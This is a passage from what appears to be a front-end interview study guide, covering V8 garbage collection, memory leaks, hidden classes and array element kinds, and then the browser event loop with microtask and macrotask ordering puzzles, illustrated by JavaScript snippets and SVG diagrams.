  <rect x="222" y="138" width="68" height="34" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="256.0" y="159.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">{ big }</text>
  <rect x="322" y="138" width="50" height="34" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="347.0" y="159.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">[ ]</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="152.0,155.0 215.0,155.0"/>
  <path d="M222.0,155.0L215.0,159.0L215.0,151.0Z" fill="var(--accent)"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="290.0,155.0 315.0,155.0"/>
  <path d="M322.0,155.0L315.0,159.0L315.0,151.0Z" fill="var(--accent)"/>
  <text x="296" y="96" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">objects, arrays, closures</text>
  <text x="200" y="225" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">f returns: its frame is freed at once.</text>
  <text x="200" y="242" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The object has no reference left, so GC may take it.</text>
</svg>
```

### Q7. How does garbage collection work in V8?

V8 uses a **generational, mark-and-sweep** collector built on the observation that **most objects die young** ("the generational hypothesis").

- The heap is split into a small **young generation (nursery)** and a large **old generation**.
- **Minor GC (Scavenge)** runs frequently on the young generation: it's a fast copying collector that moves surviving objects to a second space and eventually promotes long-lived survivors to the old generation. Cheap because most young objects are already dead.
- **Major GC (Mark-Compact)** runs on the whole heap infrequently: **mark** everything reachable from **roots** (the stack, global objects, handles), **sweep** the unreachable, and **compact** to reduce fragmentation.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 264" role="img" aria-label="New objects start in the young generation, survivors are copied and later promoted to the old generation" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Generational GC: most objects die young</text>
  <rect x="12" y="52" width="222" height="104" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="123" y="70" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Young generation (small)</text>
  <rect x="24" y="82" width="84" height="40" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="66.0" y="106.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">new objects</text>
  <rect x="148" y="82" width="74" height="40" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="185.0" y="106.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">survivors</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="108.0,102.0 141.0,102.0"/>
  <path d="M148.0,102.0L141.0,106.0L141.0,98.0Z" fill="var(--accent)"/>
  <text x="128" y="95" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">copy</text>
  <text x="123" y="145" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">the rest is already dead</text>
  <rect x="288" y="52" width="100" height="104" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="338" y="70" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Old</text>
  <text x="338" y="86" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">(large)</text>
  <rect x="298" y="98" width="80" height="40" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="338.0" y="122.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">long-lived</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="222.0,102.0 291.0,102.0"/>
  <path d="M298.0,102.0L291.0,106.0L291.0,98.0Z" fill="var(--accent)"/>
  <text x="261" y="95" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">promote</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="19.0,172.0 227.0,172.0"/>
  <path d="M234.0,172.0L227.0,176.0L227.0,168.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M12.0,172.0L19.0,168.0L19.0,176.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="123" y="188" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Minor GC: frequent, cheap</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="19.0,204.0 381.0,204.0"/>
  <path d="M388.0,204.0L381.0,208.0L381.0,200.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M12.0,204.0L19.0,200.0L19.0,208.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="220" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Major GC: whole heap, infrequent. Mark, sweep, compact.</text>
  <text x="200" y="256" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">An object survives only if a root still reaches it.</text>
</svg>
```

To keep pauses short, V8 does much of this **incrementally, concurrently, and with parallel threads** (Orinoco), but some phases are still **stop-the-world**. Reachability is the whole game: an object survives GC if and only if there's a chain of references to it from a root.

### Q8. What keeps an object alive / what makes it eligible for garbage collection?

An object is **reachable** (kept alive) if there's any reference path from a **GC root** to it. Roots include the current call stack (locals in active frames), global variables, and live closures. When the last reference is gone, it becomes **unreachable** and eligible for collection.

```javascript
let a = { v: 1 };
let b = a;      // 2 references to the same object
a = null;       // still reachable via b — NOT collected
b = null;       // now unreachable → eligible for GC
```

Crucially, GC is about reachability, **not** whether you'll actually use the object again. A cache you never read, a closure holding a huge array, a detached DOM node referenced by a listener — all still *reachable*, all kept. This is exactly why "the language has a GC" does not prevent leaks.

### Q9. What is a memory leak in a GC language, and how do you find one?

A leak is memory that's **still reachable but will never be used again**, so GC can't reclaim it and the heap grows unbounded. Classic front-end sources:

- **Forgotten timers/intervals** — `setInterval` whose callback closes over big state and is never `clearInterval`'d.
- **Dangling event listeners** — `addEventListener` on `window`/`document` not removed when a component unmounts, keeping the handler (and its closure) alive.
- **Detached DOM nodes** — you removed a node from the tree but a JS variable or listener still references it, so the whole subtree stays in memory.
- **Growing caches / arrays** — an unbounded `Map`/array you push into forever.
- **Closures** capturing more than they need.

Find them in DevTools: **Memory → Heap snapshot** (take one, act, take another, compare "objects allocated between snapshots"), the **Allocation timeline**, and the **Performance monitor**'s JS heap graph — a sawtooth that keeps climbing after GC is the tell. `WeakMap`/`WeakRef` let you hold references that *don't* prevent collection.

### Q10. Why can `delete obj.prop` hurt performance?

`delete` doesn't just remove a value — it **changes the object's hidden class** and often forces V8 to abandon the fast shape-based representation and switch the object into **dictionary (hash-table) mode**, which is slower for every subsequent property access and defeats the inline caches at every site that touches it.

```javascript
// slow: mutates shape, may trigger dictionary mode
delete user.sessionToken;

// fast on hot objects: keep the shape, clear the value
user.sessionToken = null;
```

For objects you genuinely use as dynamic key-value stores, prefer a **`Map`** — it's built for insertion/deletion and doesn't carry hidden-class baggage. Reserve plain objects (and stable shapes) for record-like data.

### Q11. Why are packed arrays faster than "holey" arrays, and how do you keep arrays fast?

V8 tracks an **elements kind** for each array, from fast to slow: `PACKED_SMI` (dense small ints) → `PACKED_DOUBLE` → `PACKED_ELEMENTS` (objects) → and the `HOLEY_*` variants (arrays with gaps). Transitions only go one direction — toward slower — and never back.

```javascript
const a = [1, 2, 3];   // PACKED_SMI_ELEMENTS — fastest
a.push(4.5);           // → PACKED_DOUBLE
a.push('x');           // → PACKED_ELEMENTS
const b = [1, 2, 3];
b[100] = 4;            // creates holes → HOLEY_* (slower element access)
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 268" role="img" aria-label="Array element kinds go from small integers to doubles to any element, and from packed to holey, never back" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Array kinds only move towards slower</text>
  <rect x="14" y="48" width="146" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="87.0" y="67.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">PACKED_SMI</text>
  <rect x="242" y="48" width="146" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="315.0" y="67.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">HOLEY_SMI</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="160.0,63.0 235.0,63.0"/>
  <path d="M242.0,63.0L235.0,67.0L235.0,59.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="201" y="57" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">gap</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="87.0,78.0 87.0,103.0"/>
  <path d="M87.0,110.0L83.0,103.0L91.0,103.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="315.0,78.0 315.0,103.0"/>
  <path d="M315.0,110.0L311.0,103.0L319.0,103.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="95" y="98" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">push(4.5)</text>
  <text x="307" y="98" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">push(4.5)</text>
  <rect x="14" y="110" width="146" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="87.0" y="129.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">PACKED_DOUBLE</text>
  <rect x="242" y="110" width="146" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="315.0" y="129.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">HOLEY_DOUBLE</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="160.0,125.0 235.0,125.0"/>
  <path d="M242.0,125.0L235.0,129.0L235.0,121.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="201" y="119" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">gap</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="87.0,140.0 87.0,165.0"/>
  <path d="M87.0,172.0L83.0,165.0L91.0,165.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="315.0,140.0 315.0,165.0"/>
  <path d="M315.0,172.0L311.0,165.0L319.0,165.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="95" y="160" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">push('x')</text>
  <text x="307" y="160" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">push('x')</text>
  <rect x="14" y="172" width="146" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="87.0" y="191.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">PACKED_ELEMENTS</text>
  <rect x="242" y="172" width="146" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="315.0" y="191.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">HOLEY_ELEMENTS</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="160.0,187.0 235.0,187.0"/>
  <path d="M242.0,187.0L235.0,191.0L235.0,183.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="201" y="181" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">gap</text>
  <text x="87" y="40" text-anchor="middle" font-size="11.5" fill="var(--accent)">fastest</text>
  <text x="200" y="243" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">[1, 2, 3] starts top left; b[100] = 4 leaves a gap.</text>
  <text x="200" y="260" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">No arrow points back: a kind never improves again.</text>
</svg>
```

Guidelines: **don't pre-size with holes** (`new Array(n)` then sparse fill), don't create gaps, keep element **types uniform**, and don't `delete` array elements (leaves holes). Contiguous, single-type arrays let V8 use the tightest, fastest representation.

### Q12. How is this relevant to front-end performance — give a concrete example.

Take a scroll or `mousemove` handler that runs dozens of times a second. If it's monomorphic, stable-typed, and doesn't allocate, it stays optimized and cheap. If it builds a fresh object of varying shape each call, or deopts on a type change, or allocates garbage every frame, you get two problems: the handler itself is slow, **and** the per-frame allocations trigger frequent **minor GCs** whose stop-the-world pauses drop frames.

```javascript
// bad: allocates a new object every event → GC pressure + shape churn
el.addEventListener('mousemove', e => {
  const p = { x: e.clientX, y: e.clientY, t: performance.now() };
  update(p);
});

// better: reuse, avoid per-frame allocation, keep shapes stable
const p = { x: 0, y: 0, t: 0 };
el.addEventListener('mousemove', e => {
  p.x = e.clientX; p.y = e.clientY; p.t = e.timeStamp;
  update(p);
}, { passive: true });
```

This is why "just profile it" beats guessing: the DevTools Performance panel shows the GC sawtooth and the deopts directly. It ties straight into INP (see [[the-event-loop-async-js]]).

### Q13. What is a stack overflow, and how do you fix deep recursion?

A **stack overflow** happens when the call stack exceeds its fixed size — typically unbounded or too-deep recursion — throwing `RangeError: Maximum call stack size exceeded`. JS engines historically don't do **tail-call optimization** (the ES2015 spec included proper tail calls, but only JavaScriptCore/Safari shipped it), so a recursive call that "should" reuse the frame still grows the stack.

Fixes:
- **Rewrite as iteration** with an explicit stack/queue (works for tree/graph traversal).
- **Trampolining** — return thunks and loop over them instead of recursing.
- **Break work up** across event-loop tasks for very large workloads (also keeps the main thread responsive — see [[the-event-loop-async-js]]).

```javascript
// recursion → iteration with an explicit stack
function sumTree(root) {
  let total = 0, stack = [root];
  while (stack.length) {
    const n = stack.pop();
    total += n.value;
    for (const c of n.children) stack.push(c);
  }
  return total;
}
```

### Q14. Are V8, JavaScriptCore, and SpiderMonkey meaningfully different?

Conceptually they're the same **tiered-JIT + generational-GC** design; the details and tier names differ. Worth knowing so you don't over-index on Chrome:

| | Engine | Interpreter / baseline | Optimizing JIT |
|---|---|---|---|
| Chrome/Edge/Node | **V8** | Ignition, Sparkplug | TurboFan (+ Maglev mid-tier) |
| Safari/WebKit | **JavaScriptCore** | LLInt, Baseline | DFG → FTL |
| Firefox | **SpiderMonkey** | Interpreter, Baseline | IonMonkey / Warp |

All use hidden-class/shape + inline-cache tricks and generational GC. The performance *advice* (stable shapes, monomorphic sites, avoid per-frame allocation) is portable across all three. JSC uniquely ships proper tail calls; V8 uniquely exposes the richest tracing flags in Node.

### Q15. Why does a huge JavaScript bundle cost more than just download time?

Because the engine still has to **parse and compile** every byte you ship, on the main thread, before (and during) execution. Even with lazy parsing (V8 defers fully parsing functions until first call), a multi-megabyte bundle incurs real **parse + compile CPU**, especially painful on low-end mobile where that time can dwarf network time.

Consequences and mitigations:
- **Code-split** so a route only parses the JS it needs (dynamic `import()`).
- **Tree-shake** dead code so it's never parsed at all.
- Ship less: parse cost is roughly proportional to bytes of JS.
- Defer non-critical scripts so parsing doesn't block first interaction.

This is the engine-level reason "JS is the most expensive byte you can ship" — an image byte is cheap to decode off-thread; a JS byte must be parsed and compiled on the main thread. Feeds directly into loading performance and TTI/INP.

### Q16. What's the difference between the JS engine and the JS runtime?

The **engine** (V8, JSC, SpiderMonkey) is *just* the language: parser, interpreter, JIT, GC, and the built-in objects the spec defines (`Object`, `Array`, `Promise`, `Math`). It knows nothing about the DOM, `setTimeout`, `fetch`, or the event loop.

The **runtime** is the engine **plus the host environment's APIs and the event loop**. In the browser that host is the renderer process: it provides `window`, the DOM, timers, `fetch`, `requestAnimationFrame`, storage, and the task/microtask queues. In Node it's libuv + the Node APIs (`fs`, `http`, `process`).

```text
┌───────────────────── Browser runtime ─────────────────────┐
│  Web APIs: DOM, fetch, setTimeout, rAF, storage…           │
│  Event loop + task/microtask queues                        │
│  ┌────────────── V8 engine ──────────────┐                 │
│  │ parse → bytecode → JIT, heap, GC, stack│                │
│  └────────────────────────────────────────┘                │
└────────────────────────────────────────────────────────────┘
```

So "single-threaded" refers to the engine's one call stack; the *runtime* has extra threads (network, timers, compositor) that hand work back via queues — the subject of [[the-event-loop-async-js]].

## The Event Loop & Async JS

### Summary

**What this topic covers**

How single-threaded JavaScript does many things "at once" without threads you control — the concurrency model that governs every timer, promise, fetch, and animation frame in the browser. This is the most-asked front-end topic after "what's the DOM," because it explains both correctness ("in what order does this log?") and performance ("why did the page freeze?"). Four concern areas: (1) the **single-threaded model** — one call stack, one main thread that also does layout and paint; (2) the **queues** — the **macrotask** queue (timers, events, I/O) versus the **microtask** queue (promises, `queueMicrotask`, `MutationObserver`) and the rule that **microtasks fully drain between macrotasks**; (3) **rendering integration** — where **`requestAnimationFrame`** fits, when paint happens, and how blocking JS freezes the UI; and (4) **practical async** — `setTimeout(0)` vs `Promise.resolve().then`, ordering puzzles, `async/await` desugaring, and why long tasks wreck INP. The 16 questions run from "what is the event loop" to diagnosing jank. Cross-reference the **Concurrency** primer for the general model — here it's strictly the browser's version. Builds directly on the call stack from [[the-javascript-engine]].

**Mental model**

Picture the main thread as a single worker with a to-do list and a strict ritual. The worker can only do one thing at a time (one **call stack**). When the stack is empty, it runs the **event loop**: (1) take **one** macrotask off the task queue and run it to completion; (2) then **drain the entire microtask queue** — running microtasks, including any that other microtasks schedule, until it's empty; (3) if it's time to render, run **`requestAnimationFrame`** callbacks, then style/layout/paint; (4) go back for the next macrotask. The two load-bearing facts: **JS runs to completion** — a task is never interrupted mid-function, so nothing else (including rendering) happens until your function returns; and **microtasks jump the queue** — they all run before the next macrotask and before the next paint. That's why a promise chain resolves "before" a `setTimeout(0)` queued earlier, and why an infinite microtask loop can starve rendering entirely. Async doesn't mean parallel: the network/timer work happens off-thread, but your *callback* always waits its turn on the one main thread.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 284" role="img" aria-label="One turn of the event loop: run one macrotask, drain every microtask, then maybe render, then repeat" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">One turn of the event loop</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="46" text-anchor="start">Macrotask queue</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="120" text-anchor="start">Microtask queue</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="194" text-anchor="start">Only if a frame is due</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="54" width="46" height="28" rx="5"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="33" y="72" text-anchor="middle">I/O</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="60" y="54" width="46" height="28" rx="5"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="83" y="72" text-anchor="middle">timer</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="110" y="54" width="46" height="28" rx="5"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="133" y="72" text-anchor="middle">click</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="10" y="128" width="46" height="28" rx="5"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="33" y="146" text-anchor="middle">then</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="60" y="128" width="46" height="28" rx="5"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="83" y="146" text-anchor="middle">then</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="110" y="128" width="46" height="28" rx="5"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="133" y="146" text-anchor="middle">await</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="202" width="46" height="28" rx="5"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="33" y="220" text-anchor="middle">rAF</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="60" y="202" width="46" height="28" rx="5"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="83" y="220" text-anchor="middle">layout</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="110" y="202" width="46" height="28" rx="5"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="133" y="220" text-anchor="middle">paint</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="202" y="46" width="150" height="42" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="277" y="63.6" text-anchor="middle">1. Run one task</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="277" y="78.6" text-anchor="middle">to completion</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="202" y="120" width="150" height="42" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="277" y="137.6" text-anchor="middle">2. Drain them all</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="277" y="152.6" text-anchor="middle">even new arrivals</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="202" y="194" width="150" height="42" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="277" y="211.6" text-anchor="middle">3. Render</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="277" y="226.6" text-anchor="middle">then loop</text>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="156,68 192,68"/>
  <path fill="var(--accent)" d="M200,68L192,72.5L192,63.5Z"/>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="156,142 192,142"/>
  <path fill="var(--accent)" d="M200,142L192,146.5L192,137.5Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="156,216 192,216"/>
  <path fill="currentColor" fill-opacity=".8" d="M200,216L192,220.5L192,211.5Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="277,88 277,110"/>
  <path fill="currentColor" fill-opacity=".8" d="M277,118L272.5,110L281.5,110Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="277,162 277,184"/>
  <path fill="currentColor" fill-opacity=".8" d="M277,192L272.5,184L281.5,184Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="352,215 378,215 378,67 362,67"/>
  <path fill="currentColor" fill-opacity=".8" d="M354,67L362,62.5L362,71.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="258" text-anchor="middle">Nothing else, painting included, gets a turn</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="273" text-anchor="middle">until your function returns.</text>
</svg>
```

**Key terms**

- **Call stack** — the single stack of function frames; the event loop only proceeds when it's empty.
- **Event loop** — the algorithm that repeatedly pulls the next task, drains microtasks, and renders.
- **Macrotask (task)** — a unit of work from a task source: `setTimeout`/`setInterval` callbacks, DOM events, I/O, `postMessage`, `MessageChannel`. One runs per loop turn.
- **Microtask** — a higher-priority job: **Promise** reactions (`.then`/`catch`/`finally`, `await` continuations), `queueMicrotask`, `MutationObserver` callbacks. The **entire** queue drains after each macrotask.
- **`requestAnimationFrame` (rAF)** — a callback that runs *right before* the browser paints, ~60 times/sec; the correct place for visual updates.
- **Rendering steps** — style → layout → paint → composite, run by the browser between tasks when needed (see the rendering-path topic).
- **`requestIdleCallback`** — runs low-priority work during idle time between frames.
- **Starvation** — when a flood of microtasks (or a long task) prevents rendering or later tasks from running.
- **Long task** — main-thread work >50ms; the direct cause of poor **INP** and unresponsive UI.
- **`await`** — syntactic sugar that pauses an `async` function and schedules its continuation as a **microtask** when the awaited promise settles.
- **Task source / prioritization** — the spec allows the browser to pick which task queue to service (e.g. user input can be prioritized), but microtasks always drain first.

**Why interviewers ask this**

It's the single best predictor of whether someone can reason about async correctness *and* performance. Juniors can often recite "JS is single-threaded" but can't order a mixed `setTimeout`/`Promise`/`await` snippet, and they conflate "async" with "parallel." Seniors nail the ordering, explain *why* (microtask drain, run-to-completion), and immediately connect it to real problems: "this analytics loop is a long task, that's your INP regression," or "you're doing layout reads in a `mousemove` handler, that's why scroll janks." The ordering puzzle is a proxy for a deeper skill — building an accurate mental model of a system and executing it in your head. It also gates real bugs: race conditions in data fetching, `await` in loops serializing requests, state updates that batch unexpectedly. Get the event loop right and most async debugging becomes mechanical.

**Common confusions**

- "Async means multithreaded/parallel." — No. The async *work* may happen off-thread, but your JS callbacks all run on the one main thread, one at a time.
- "`setTimeout(fn, 0)` runs immediately / right now." — It queues a **macrotask** for *after* the current task and *after* all pending microtasks (and clamps to ~4ms when nested). A `Promise.resolve().then(fn)` queued later still runs first.
- "Microtasks and macrotasks are the same queue." — Different queues with different priority; **all** microtasks drain between macrotasks.
- "`await` blocks the thread." — It pauses only *that async function* and yields the thread; the continuation resumes later as a microtask.
- "Rendering happens whenever state changes." — The browser only gets a chance to render *between* tasks, after microtasks drain; a long synchronous task blocks paint entirely.
- "Promises run on a background thread." — The promise *executor* runs synchronously on the main thread; only the `.then` reactions are deferred as microtasks.

**What follows from this topic**

The call stack the loop watches is the one from [[the-javascript-engine]], and a stop-the-world GC pause is effectively an invisible long task. Blocking the main thread is the root cause behind the runtime web-performance topic (jank, dropped frames, INP) — the fix is often to offload to a **Web Worker** or slice work across tasks. `MutationObserver` and `IntersectionObserver` (Web APIs) schedule via this same machinery. The ordering discipline here underpins data-fetching patterns (parallel vs waterfall requests). And the microtask/macrotask split mirrors the general Concurrency primer's scheduling discussion — read that for the CPU-level model, this for the browser's.

### Q1. What is the event loop?

The **event loop** is the browser's mechanism for running JavaScript concurrently on a **single thread**. JS itself has no built-in concurrency — it's one call stack. The runtime (browser) provides Web APIs (timers, network, DOM events) that do work off the main thread and, when done, place a **callback** on a **queue**. The event loop is the simple algorithm that ties it together:

```text
while (true) {
  task = taskQueue.dequeue();   // take ONE macrotask
  run(task);                    // run it to completion (stack empties)
  drainMicrotasks();            // run ALL microtasks
  if (timeToRender) render();   // rAF, style, layout, paint
}
```

So JS never "waits" — it registers a callback and returns, freeing the stack; later, when the stack is empty, the loop runs the queued callback. The one-line answer: "It's what lets single-threaded JS handle async — it pulls queued callbacks and runs them one at a time whenever the call stack is empty."

### Q2. What's the difference between the macrotask queue and the microtask queue?

Two queues with different sources and — critically — different scheduling priority.

| | Macrotask (task) queue | Microtask queue |
|---|---|---|
| Sources | `setTimeout`/`setInterval`, DOM events, I/O, `postMessage`, `MessageChannel`, `setImmediate` (Node) | Promise reactions (`.then/.catch/.finally`, `await`), `queueMicrotask`, `MutationObserver` |
| How many run per loop turn | **One** | **All of them** (queue is drained) |
| When | Once per event-loop iteration | Immediately after the current task/microtask, before the next macrotask **and before rendering** |
| Can schedule more that run in the same turn? | No — new macrotasks wait for a future turn | Yes — microtasks queued during draining run in the same drain |

The load-bearing rule: **after each macrotask, the engine drains the entire microtask queue before doing anything else** (including the next macrotask and the next paint). That single rule explains almost every ordering puzzle.

### Q3. What does this log, and why?

```javascript
console.log('A');
setTimeout(() => console.log('B'), 0);
Promise.resolve().then(() => console.log('C'));
console.log('D');
```

Output: **A, D, C, B**.

- `'A'` — synchronous, runs now.
- `setTimeout(…0)` — queues `'B'` as a **macrotask**.
- `Promise.resolve().then` — queues `'C'` as a **microtask**.
- `'D'` — synchronous, runs now.
- The current task (the top-level script) finishes → the engine **drains microtasks** → `'C'`.
- Next loop turn takes the next **macrotask** → `'B'`.

The insight to voice: the top-level script is itself a macrotask; when it ends, all microtasks run before any `setTimeout` callback, no matter that the timer was scheduled first.

### Q4. Order this harder one with async/await.

```javascript
console.log('1');
setTimeout(() => console.log('2'), 0);
async function f() {
  console.log('3');
  await null;
  console.log('4');
}
f();
Promise.resolve().then(() => console.log('5'));
console.log('6');
```

Output: **1, 3, 6, 4, 5, 2**.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 254" role="img" aria-label="The script logs 1, 3 and 6, then the microtask queue logs 4 and 5, then the timer macrotask logs 2" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Why it logs 1, 3, 6, 4, 5, 2</text>
  <rect x="14" y="34" width="160" height="40" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="94" y="51" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">1. Script runs</text>
  <text x="94" y="67" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">synchronous code</text>
